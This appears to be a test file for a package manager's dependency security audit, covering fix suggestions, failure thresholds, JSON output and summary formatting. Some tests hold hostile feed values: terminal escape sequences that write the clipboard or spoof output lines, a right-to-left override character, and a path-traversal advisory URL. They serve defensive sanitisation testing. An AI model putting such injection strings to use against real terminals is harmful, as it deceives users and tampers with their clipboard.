    t.strictSame(await withWorkspaces(['packages/b']), [
      'fix: vlt install -w packages/b pkg@^1.0.1',
    ])
    t.strictSame(
      await withWorkspaces(['packages/c', 'packages/b']),
      [
        'fix: vlt install -w packages/b pkg@^1.0.1',
        'fix: vlt install -w packages/c pkg@^1.0.1',
      ],
      'one command per workspace',
    )
    t.strictSame(
      await withWorkspaces(['packages/b'], { root: true }),
      [
        'fix: vlt install pkg@^1.0.1',
        'fix: vlt install -w packages/b pkg@^1.0.1',
      ],
      'the project root first',
    )
    t.equal(await withWorkspaces(['packages/b c']), undefined)
    t.strictSame(
      await withWorkspaces(['packages/c', 'packages/b'], {
        root: true,
        spec: '^1.0.0',
      }),
      ['fix: vlt update pkg (installs 1.5.0)'],
      'ranges that allow a checked version need one update',
    )
  })

  t.test('direct, and held by other dependents', async t => {
    const held = (range: string, lookup: LookupScript = {}) =>
      fix(graph => {
        const node = place(
          graph,
          graph.mainImporter,
          'pkg',
          '1.0.0',
          {
            spec: '1.0.0',
          },
        )
        const parent = place(
          graph,
          graph.mainImporter,
          'parent',
          '1.0.0',
        )
        graph.addEdge(
          'prod',
          Spec.parse('pkg', range, specOptions),
          parent,
          node,
        )
        return { node, alerts: [cve('CVE-2026-0001')] }
      }, lookup)
    t.strictSame(await held('1.0.0'), [
      'fix: vlt install pkg@^1.0.1',
      'blocked: 1.0.1 is not allowed by parent (1.0.0)',
    ])
    t.strictSame(await held('^1.0.0'), [
      'fix: vlt install pkg@^1.0.1',
      'reachable: 1.0.1 is allowed by every other dependent, `vlt update pkg` installs 1.5.0',
    ])
    // `^1.0.1` reaches a flagged release: the fix saves the version
    // itself, and what the other dependents get is still checked
    const flagged15 = {
      reports: {
        'pkg@1.5.0': [
          cve('CVE-2026-0009', {
            vulnerableVersionRange: '= 1.5.0',
            firstPatchedVersionIdentifier: '2.0.0',
          }),
        ],
      },
    }
    t.strictSame(await held('~1.0.0', flagged15), [
      'fix: vlt install pkg@1.0.1',
      'reachable: 1.0.1 is allowed by every other dependent, `vlt update pkg` installs 1.0.1 and 1.0.2',
    ])
    t.equal(
      await held('^1.0.0', flagged15),
      undefined,
      'nothing when `vlt update` would install a flagged release',
    )
    t.equal(
      await held('latest'),
      undefined,
      'nothing when a dependent declares no range',
    )
    t.equal(
      await fix(graph => {
        const node = place(graph, graph.mainImporter, 'pkg', '1.0.0')
        const git = placeOther(graph, 'gitdep', { git: true })
        graph.addEdge(
          'prod',
          Spec.parse('pkg', 'github:a/pkg', specOptions),
          git,
          node,
        )
        return { node, alerts: [cve('CVE-2026-0001')] }
      }),
      undefined,
      'no `vlt update` alone past a dependent with no range',
    )
    t.strictSame(
      await held('~1.0.0'),
      [
        'fix: vlt install pkg@^1.0.1',
        'reachable: 1.0.1 is allowed by every other dependent, `vlt update pkg` installs 1.0.2 and 1.5.0',
      ],
      'and the range the fix saves, updated alike',
    )
    const exact = newGraph()
    const node = place(exact, exact.mainImporter, 'pkg', '1.0.0', {
      spec: '1.0.0',
    })
    const parent = place(exact, exact.mainImporter, 'parent', '1.0.0')
    exact.addEdge(
      'prod',
      Spec.parse('pkg', '~1.0.0', specOptions),
      parent,
      node,
    )
    t.strictSame(
      onlyPackage(
        await audit(
          exact,
          new Map([[node, [cve('CVE-2026-0001')]]]),
          {
            savePrefix: '',
          },
        ),
      ).remediation,
      [
        'fix: vlt install pkg@1.0.1',
        'reachable: 1.0.1 is allowed by every other dependent, `vlt update pkg` installs 1.0.1 and 1.0.2',
      ],
      'save-exact',
    )
  })

  t.test('transitive', async t => {
    const transitive = (
      ranges: string[],
      name = 'dep',
      lookup: LookupScript = {},
    ) =>
      fix(graph => {
        let node: Node | undefined
        ranges.forEach((range, i) => {
          const parent = place(
            graph,
            graph.mainImporter,
            `parent${i}`,
            '1.0.0',
          )
          if (node) {
            graph.addEdge(
              'prod',
              Spec.parse(`${name}${i}`, range, specOptions),
              parent,
              node,
            )
          } else {
            node = place(graph, parent, name, '1.0.0', {
              spec: range,
            })
          }
        })
        return { node: node!, alerts: [cve('CVE-2026-0001')] }
      }, lookup)
    t.strictSame(await transitive(['^1.0.0', '1.x']), [
      'reachable: 1.0.1 is allowed by every dependent, `vlt update dep` installs 1.5.0',
    ])
    t.strictSame(await transitive(['^1.0.0'], 'Bad_Name'), [
      'reachable: 1.0.1 is allowed by every dependent',
    ])
    t.strictSame(await transitive(['^1.0.0', '1.0.0', '~1.0.0']), [
      'blocked: 1.0.1 is not allowed by parent1 (1.0.0)',
    ])
    t.strictSame(
      await transitive(['^1.0.0', 'npm:dep@1.0.0']),
      ['blocked: 1.0.1 is not allowed by parent1 (1.0.0)'],
      'an alias declares the range of the spec it stands for',
    )
    t.strictSame(
      await transitive([
        '1.0.0',
        '1.0.0',
        '1.0.0',
        '1.0.0',
        '1.0.0',
        '1.0.0',
        '1.0.0',
      ]),
      [
        'blocked: 1.0.1 is not allowed by parent0 (1.0.0), parent1 (1.0.0), parent2 (1.0.0), parent3 (1.0.0), parent4 (1.0.0), and 2 more',
      ],
    )
    t.equal(
      await transitive(['latest']),
      undefined,
      'no line when no dependent declares a range',
    )
    t.equal(
      await transitive(['^1.0.0', 'npm:dep@latest']),
      undefined,
      'no line when one dependent declares no range',
    )
    t.strictSame(
      await transitive(['^1.0.0', 'npm:dep@latest', '1.0.0']),
      ['blocked: 1.0.1 is not allowed by parent2 (1.0.0)'],
      'a dependent with no range does not hide one that blocks',
    )

    // two dependents of one name, whose ranges print alike once cut
    // to length: the one that blocks still counts
    const prefix = '>=0.0.0 <0.0.1 || '.repeat(4)
    t.strictSame(
      await fix(graph => {
        const one = place(
          graph,
          graph.mainImporter,
          'parent',
          '1.0.0',
        )
        const two = place(
          graph,
          graph.mainImporter,
          'parent',
          '2.0.0',
          {
            as: 'parent-two',
            spec: 'npm:parent@2.0.0',
          },
        )
        const node = place(graph, one, 'dep', '1.0.0', {
          spec: `${prefix}^1.0.0`,
        })
        graph.addEdge(
          'prod',
          Spec.parse('dep', `${prefix}1.0.0`, specOptions),
          two,
          node,
        )
        return { node, alerts: [cve('CVE-2026-0001')] }
      }),
      [
        `blocked: 1.0.1 is not allowed by parent (${prefix.slice(0, 64)}…)`,
      ],
    )

    t.strictSame(
      await fix(graph => {
        const parent = place(
          graph,
          graph.mainImporter,
          'parent',
          '1.0.0',
        )
        const node = place(graph, parent, 'dep', '1.0.0', {
          as: 'old-dep',
          spec: 'npm:dep@^1.0.0',
        })
        return { node, alerts: [cve('CVE-2026-0001')] }
      }),
      ['reachable: 1.0.1 is allowed by every dependent'],
      'no `vlt update dep` for a copy that only an alias leads to',
    )
  })

  t.test('a long name is kept whole', async t => {
    // the longest the npm registry accepts
    const name = `a${'-'.repeat(212)}z`
    const alias = `b${'-'.repeat(212)}z`
    const graph = newGraph()
    const node = place(graph, graph.mainImporter, name, '1.0.0')
    place(graph, graph.mainImporter, name, '1.0.0', {
      as: alias,
      spec: `npm:${name}@^1.0.0`,
    })
    // two more that only differ at their last character, with no
    // security data
    const missing = [`c${'-'.repeat(212)}x`, `c${'-'.repeat(212)}y`]
    for (const other of missing) {
      place(graph, graph.mainImporter, other, '1.0.0')
    }
    const result = await audit(
      graph,
      new Map([[node, [cve('CVE-2026-0001')]]]),
    )
    const pkg = onlyPackage(result)
    t.equal(pkg.name, name)
    t.strictSame(pkg.aliases, [alias])
    t.strictSame(
      result.noData,
      missing.map(other => `${other}@1.0.0`),
    )
  })

  t.test('no dependent at all', async t => {
    const graph = newGraph()
    const orphan = graph.addNode(
      joinDepIDTuple(['registry', '', 'orphan@1.0.0']),
      { name: 'orphan', version: '1.0.0' },
    )
    const result = await audit(
      graph,
      new Map([[orphan, [cve('CVE-2026-0001')]]]),
    )
    t.equal(onlyPackage(result).remediation, undefined)
  })

  t.test('what vlt update installs is checked', async t => {
    const update = (
      lookup: LookupScript,
      ranges = ['^1.0.0'],
      alerts = [cve('CVE-2026-0001')],
    ) =>
      fix(graph => {
        let node: Node | undefined
        ranges.forEach((range, i) => {
          const parent = place(
            graph,
            graph.mainImporter,
            `parent${i}`,
            '1.0.0',
          )
          if (node) {
            graph.addEdge(
              'prod',
              Spec.parse('dep', range, specOptions),
              parent,
              node,
            )
          } else {
            node = place(graph, parent, 'dep', '1.0.0', {
              spec: range,
            })
          }
        })
        return { node: node!, alerts }
      }, lookup)
    t.strictSame(
      await update({}, ['^1.0.0', '~1.0.0']),
      [
        'reachable: 1.0.1 is allowed by every dependent, `vlt update dep` installs 1.0.2 and 1.5.0',
      ],
      'every version it installs',
    )
    for (const [reason, lookup] of [
      [
        'has findings',
        { reports: { 'dep@1.5.0': [alert('malware')] } },
      ],
      [
        'has no security data',
        { reports: { 'dep@1.5.0': undefined } },
      ],
      [
        'is deprecated',
        {
          resolved: { '^1.0.0': '1.2.0' },
          deprecated: ['dep@1.2.0'],
        },
      ],
      ['is older than the fix', { resolved: { '^1.0.0': '1.0.0' } }],
      ['is not published', { resolved: { '^1.0.0': '1.9.9' } }],
      ['is not a version', { resolved: { '^1.0.0': 'nope' } }],
      ['cannot be resolved', { fail: 'resolve' }],
    ] as [string, LookupScript][]) {
      t.equal(
        await update(lookup),
        undefined,
        `no line when what it installs ${reason}`,
      )
    }
    t.equal(
      await update(
        { resolved: { '^1.0.0': '1.0.2' } },
        ['^1.0.0'],
        [
          cve('CVE-2026-0001', {
            vulnerableVersionRange: '< 1.0.1; = 1.0.2',
            firstPatchedVersionIdentifier: '1.0.1',
          }),
        ],
      ),
      undefined,
      'no line when what it installs is in an advisory range',
    )
  })

  t.test('dependents outside the audited subgraph', async t => {
    const graph = newGraph()
    const inside = place(graph, graph.mainImporter, 'inside', '1.0.0')
    const outside = place(
      graph,
      graph.mainImporter,
      'outside',
      '1.0.0',
    )
    const dep = place(graph, inside, 'dep', '1.0.0')
    graph.addEdge(
      'prod',
      Spec.parse('dep', '1.0.0', specOptions),
      outside,
      dep,
    )
    const result = await audit(
      graph,
      new Map([[dep, [cve('CVE-2026-0001')]]]),
      {
        subgraph: {
          within: new Set([graph.mainImporter, inside, dep]),
          importers: new Set([graph.mainImporter]),
        },
      },
    )
    t.strictSame(onlyPackage(result).remediation, [
      'reachable: 1.0.1 is allowed by every dependent in the audited selection',
    ])
    t.equal(onlyPackage(result).path, 'my-project > inside > dep')
  })
})

t.test('auditFails', async t => {
  const graph = newGraph()
  const pkg = place(graph, graph.mainImporter, 'pkg', '1.0.0')
  const at = async (severity: string, auditLevel: AuditLevel) =>
    auditFails(
      await audit(
        graph,
        new Map([
          [pkg, [alert('cve', { severity: severity as 'low' })]],
        ]),
        { auditLevel },
      ),
    )
  t.strictSame(
    await Promise.all(
      ['low', 'medium', 'high', 'critical', 'none'].map(level =>
        at('high', level as AuditLevel),
      ),
    ),
    [true, true, true, false, false],
  )
  t.strictSame(
    await Promise.all(
      ['low', 'medium', 'high', 'critical'].map(level =>
        at('low', level as AuditLevel),
      ),
    ),
    [true, false, false, false],
  )
  t.equal(auditFails(await audit(graph, new Map([[pkg, []]]))), false)
})

t.test('auditJSON', async t => {
  const graph = newGraph()
  const pkg = place(graph, graph.mainImporter, 'pkg', '1.0.0')
  const result = await audit(
    graph,
    new Map([
      [
        pkg,
        [
          cve('CVE-2026-0001'),
          alert('gptSecurity', { severity: 'low' }),
        ],
      ],
    ]),
  )
  result.bundled.push('pkg@1.0.0')
  t.strictSame(onlyPackage(result).remediation, [
    'fix: vlt update pkg (installs 1.5.0)',
  ])
  t.equal(onlyPackage(result).findings[1]?.aiFlagged, true)
  const json = JSON.parse(
    JSON.stringify(auditJSON(result)),
  ) as Record<string, unknown>
  t.strictSame(json, {
    auditLevel: 'low',
    incomplete: false,
    summary: {
      critical: [],
      high: [
        {
          name: 'pkg',
          version: '1.0.0',
          severity: 'high',
          direct: true,
          path: 'my-project > pkg',
          pathCount: 1,
          pathCountTruncated: false,
          findings: [
            {
              kind: 'vulnerability',
              severity: 'high',
              cve: 'CVE-2026-0001',
              affects: '< 1.0.1',
              patched: '1.0.1',
            },
            { kind: 'possible-vulnerability', severity: 'low' },
          ],
        },
      ],
      medium: [],
      low: [],
    },
    total: 1,
    directCount: 1,
    indirectCount: 0,
    scannedCount: 1,
    noData: [],
    notAudited: [],
    bundled: ['pkg@1.0.0'],
  })
  t.equal(
    auditJSON({ ...result, noData: ['x@1.0.0'] }).incomplete,
    true,
  )
  t.equal(
    auditJSON({
      ...result,
      notAudited: ['x@1.0.0'],
      notAuditedRegistry: 'https://mirror.example/',
    }).incomplete,
    true,
    'a mirror that is not audited',
  )
})

t.test('formatAuditSummary', async t => {
  t.test('a selection of workspaces', async t => {
    const result = await audit(newGraph(), new Map())
    t.equal(
      formatAuditSummary({
        ...result,
        workspaces: ['apps/a', 'apps/b'],
      }),
      [
        '0 packages with security issues',
        '0 packages audited',
        'only workspaces apps/a, apps/b and what they depend on',
      ].join('\n'),
    )
    t.match(
      formatAuditSummary({ ...result, workspaces: ['apps/a'] }),
      '\nonly workspace apps/a and what it depends on',
    )
  })
  t.test('clean', async t => {
    const graph = newGraph()
    const pkg = place(graph, graph.mainImporter, 'pkg', '1.0.0')
    t.equal(
      formatAuditSummary(await audit(graph, new Map([[pkg, []]]))),
      '0 packages with security issues\n1 package audited',
    )
  })

  t.test('a --target query', async t => {
    const graph = newGraph()
    const pkg = place(graph, graph.mainImporter, 'pkg', '1.0.0')
    const result = await audit(graph, new Map([[pkg, []]]))
    result.target = ':prod'
    t.equal(
      formatAuditSummary(result),
      [
        '0 packages with security issues',
        '1 package audited',
        'only packages selected by --target :prod',
      ].join('\n'),
    )
  })

  t.test('clean, with what was not audited', async t => {
    const graph = newGraph()
    const nodes = Array.from({ length: 12 }, (_, i) =>
      place(graph, graph.mainImporter, `p${i}`, '1.0.0', {
        manifest: { bundleDependencies: ['x'] },
      }),
    )
    for (let i = 0; i < 11; i++) {
      placeOther(graph, `local${i}`, { version: '1.0.0' })
    }
    t.matchSnapshot(
      formatAuditSummary(
        await audit(graph, new Map(nodes.map(n => [n, []]))),
      ),
    )
  })

  t.test('incomplete', async t => {
    const graph = newGraph()
    const pkg = place(graph, graph.mainImporter, 'pkg', '1.0.0')
    place(graph, graph.mainImporter, 'unknown', '1.0.0')
    const clean = await audit(graph, new Map([[pkg, []]]))
    t.equal(
      formatAuditSummary(clean),
      [
        'audit incomplete: no security data for 1 package:',
        '  unknown@1.0.0',
        '1 package audited',
      ].join('\n'),
      'the incomplete line replaces the clean headline',
    )
    const flagged = await audit(
      graph,
      new Map([[pkg, [alert('malware')]]]),
    )
    t.matchSnapshot(formatAuditSummary(flagged))
  })

  t.test('packages from an unaudited default registry', async t => {
    // a mirror set as `registry` when they were installed: bare names
    // resolved through it
    const mirror = (options: Record<string, unknown>) => {
      const opts = { registries: specOptions.registries, ...options }
      const graph = new Graph({
        projectRoot: t.testdirName,
        ...opts,
        mainManifest: { name: 'my-project', version: '1.0.0' },
      })
      const add = (name: string, spec = '^1.0.0', as = name) =>
        graph.placePackage(
          graph.mainImporter,
          'prod',
          Spec.parse(as, spec, opts),
          { name, version: '1.0.0' },
        )!
      return { graph, add }
    }
    const { graph, add } = mirror({
      registry: 'https://user:secret@mirror.example/npm?x=1',
    })
    add('lodash')
    // an alias resolves through registries.npm and is audited
    const aliased = add(
      'string-width',
      'npm:string-width@^1.0.0',
      'sw',
    )
    placeOther(graph, 'local', { version: '1.0.0' })
    const result = await audit(graph, new Map([[aliased, []]]))
    t.equal(result.scannedCount, 1)
    t.equal(result.notAuditedRegistry, 'https://mirror.example/npm')
    t.equal(
      formatAuditSummary(result),
      [
        'audit incomplete: packages from https://mirror.example/npm are not audited; set `registries.npm` to it and run `vlt install` if it only mirrors the public npm registry, or run `vlt update` to install them again from the registry configured now',
        '1 package audited',
        '2 packages not audited (not from the npm registry or `registries.npm`):',
        '  local@1.0.0',
        '  lodash@1.0.0',
      ].join('\n'),
      'never the clean headline, and no credentials',
    )
    t.equal(auditFails(result), true)
    t.equal(auditFails({ ...result, auditLevel: 'none' }), false)
    const slashed = mirror({ registry: 'https://mirror.example/' })
    slashed.add('lodash')
    t.equal(
      (await audit(slashed.graph, new Map())).notAuditedRegistry,
      'https://mirror.example/',
    )
    t.equal(
      incompleteReason({ ...result, noData: ['x@1.0.0'] }),
      'no security data for 1 package; packages from https://mirror.example/npm are not audited',
    )

    // the default alias pointing at a mirror
    const alias = mirror({
      'default-registry-alias': 'mirror',
      registries: {
        ...specOptions.registries,
        mirror: 'mirror.invalid',
      },
    })
    alias.add('lodash')
    t.equal(
      (await audit(alias.graph, new Map())).notAuditedRegistry,
      'a registry with an invalid URL',
      'a registry url that does not parse is not printed',
    )
    // an alias the options no longer know is named as it is
    const ghost = newGraph()
    const node = ghost.addNode(
      joinDepIDTuple(['registry', 'ghost\u001b[2J', 'x@1.0.0']),
      { name: 'x', version: '1.0.0' },
    )
    ghost.addEdge(
      'prod',
      Spec.parse('x', '^1.0.0', specOptions),
      ghost.mainImporter,
      node,
    )
    t.equal(
      (await audit(ghost, new Map())).notAuditedRegistry,
      'the ghost[2J registry',
    )

    // a registry the dependency names, or its scope's registry, is
    // not where bare names resolve
    const named = mirror({
      registries: {
        ...specOptions.registries,
        mirror: 'https://mirror.example/',
      },
      'scoped-registries': { '@corp': 'https://corp.example/' },
    })
    named.add('a', 'registry:https://mirror.example/#a@^1.0.0')
    named.add('b', 'mirror:b@^1.0.0')
    named.add('@corp/c')
    const intended = await audit(named.graph, new Map())
    t.strictSame(intended.notAudited, [
      '@corp/c@1.0.0',
      'a@1.0.0',
      'b@1.0.0',
    ])
    t.equal(intended.notAuditedRegistry, undefined)
    t.equal(auditFails(intended), false)

    // other origins are listed and do not make the audit incomplete
    const other = newGraph()
    placeOther(other, 'local', { version: '1.0.0' })
    place(other, other.mainImporter, 'corp', '1.0.0', {
      spec: 'custom:corp@^1.0.0',
    })
    const listed = await audit(other, new Map())
    t.strictSame(listed.notAudited, ['corp@1.0.0', 'local@1.0.0'])
    t.equal(listed.notAuditedRegistry, undefined)
    t.equal(auditFails(listed), false)
    t.equal(incompleteReason(listed), undefined)
  })

  t.test('findings', async t => {
    const graph = newGraph()
    const direct = place(graph, graph.mainImporter, 'direct', '1.0.0')
    const mid = place(graph, graph.mainImporter, 'mid', '1.0.0')
    const deep = place(graph, mid, 'deep', '1.0.0')
    graph.addEdge('prod', Spec.parse('deep@^1.0.0'), direct, deep)
    const squat = place(graph, graph.mainImporter, 'lodahs', '1.0.0')
    const many = place(graph, graph.mainImporter, 'many', '1.0.0')
    const result = await audit(
      graph,
      new Map<Node, unknown[]>([
        [
          direct,
          [
            cve(
              'CVE-2026-0001',
              {
                ghsaId: 'GHSA-xxjr-mmjv-4gpg',
                cvss: { score: 9.8 },
                cwes: [{ id: 'CWE-79' }],
                title: 'Bad thing',
                kevs: [{}],
              },
              { severity: 'critical' },
            ),
            alert('gptSecurity', {
              severity: 'middle' as 'medium',
              props: {
                lastPublish: '',
                url: 'https://socket.dev/npm/package/direct',
              },
            }),
          ],
        ],
        [
          deep,
          [
            cve('CVE-2026-0002', {
              vulnerableVersionRange: '< 1.0.1',
              url: 'https://github.com/advisories/GHSA-x',
            }),
          ],
        ],
        [
          squat,
          [
            alert('didYouMean', {
              severity: 'middle' as 'medium',
              props: {
                lastPublish: '',
                alternatePackage: 'lodash',
                url: 'https://github.com/advisories/../../evil-org/repo',
              },
            }),
          ],
        ],
        [
          many,
          Array.from({ length: 52 }, (_, i) =>
            alert('mildCVE', {
              severity: 'low',
              props: { lastPublish: '', title: `finding ${i}` },
            }),
          ),
        ],
      ]),
    )
    const plain = formatAuditSummary(result)
    t.matchSnapshot(plain, 'without colors')
    t.strictSame(controlBytes(plain), [])
    t.match(plain, 'finding 0\n', 'every finding is printed')
    t.match(plain, 'finding 51\n', 'every finding is printed')
    t.notMatch(plain, /more findings?\n/, 'none is counted instead')

    const colored = formatAuditSummary(result, { colors: true })
    t.match(
      colored,
      '\x1b]8;;https://nvd.nist.gov/vuln/detail/CVE-2026-0001\x1b\\',
    )
    t.match(
      colored,
      '\x1b]8;;https://github.com/advisories/GHSA-x\x1b\\',
      'a feed advisory url is linked, labelled with its host',
    )
    t.notMatch(colored, 'socket.dev', 'other feed urls are not')
    t.notMatch(colored, 'evil-org', 'checked after normalization')
  })

  t.test('more rows than one call takes as arguments', async t => {
    // two lines per finding: 300,000 rows, past V8's argument limit
    const findings = Array.from({ length: 150_000 }, (_, i) => ({
      kind: 'vulnerability' as const,
      severity: 'low' as const,
      title: `finding ${i}`,
    }))
    const result: AuditResult = {
      auditLevel: 'low',
      summary: {
        critical: [],
        high: [],
        medium: [],
        low: [
          {
            name: 'big',
            version: '1.0.0',
            severity: 'low',
            direct: true,
            pathCount: 1,
            pathCountTruncated: false,
            findings,
          },
        ],
      },
      total: 1,
      directCount: 1,
      indirectCount: 0,
      scannedCount: 1,
      noData: [],
      notAudited: [],
      bundled: [],
    }
    t.match(formatAuditSummary(result), 'finding 149999\n')
  })

  t.test('truncated path count', async t => {
    const graph = newGraph()
    const pkg = place(graph, graph.mainImporter, 'pkg', '1.0.0')
    const result = await audit(
      graph,
      new Map([[pkg, [alert('malware')]]]),
    )
    const [found] = result.summary.critical
    found!.pathCountTruncated = true
    t.match(
      formatAuditSummary(result),
      'via my-project > pkg (and possibly more paths)',
    )
    found!.pathCount = 3
    t.match(
      formatAuditSummary(result),
      'via my-project > pkg (and 2+ more paths)',
    )
    found!.pathCountTruncated = false
    found!.pathCount = 2
    t.match(
      formatAuditSummary(result),
      'via my-project > pkg (and 1 more path)\n',
    )
    found!.pathCount = 3
    t.match(
      formatAuditSummary(result),
      'via my-project > pkg (and 2 more paths)\n',
    )
  })

  t.test('hostile feed text never reaches the terminal', async t => {
    const rlo = String.fromCodePoint(0x202e)
    const graph = newGraph()
    const pkg = place(graph, graph.mainImporter, 'pkg', '1.0.0')
    const nasty = '\x1b]52;c;ZXZpbA==\x07\x1b[2K\r\n0 packages' + rlo
    const result = await audit(
      graph,
      new Map([
        [
          pkg,
          [
            alert(`malware${nasty}`),
            alert('cve', {
              severity: nasty as 'low',
              props: {
                lastPublish: '',
                cveId: `CVE-2026-0001${nasty}` as `CVE-${string}`,
                ghsaId: nasty,
                url: `https://x.example/${nasty}`,
                title: nasty,
                vulnerableVersionRange: nasty,
                firstPatchedVersionIdentifier: `\n\n1.0.1`,
                cwes: [{ id: `CWE-1${nasty}` as `CWE-${string}` }],
              },
            }),
          ],
        ],
      ]),
    )
    for (const colors of [false, true]) {
      const out = formatAuditSummary(result, { colors })
      const allowed = colors ? [0x1b] : []
      t.strictSame(
        controlBytes(out).filter(c => !allowed.includes(c)),
        [],
      )
      t.notMatch(out, '\x07')
      t.notMatch(out, '\x1b]52')
      t.notMatch(out, rlo)
      t.notMatch(out, /^0 packages/m)
    }
  })
})
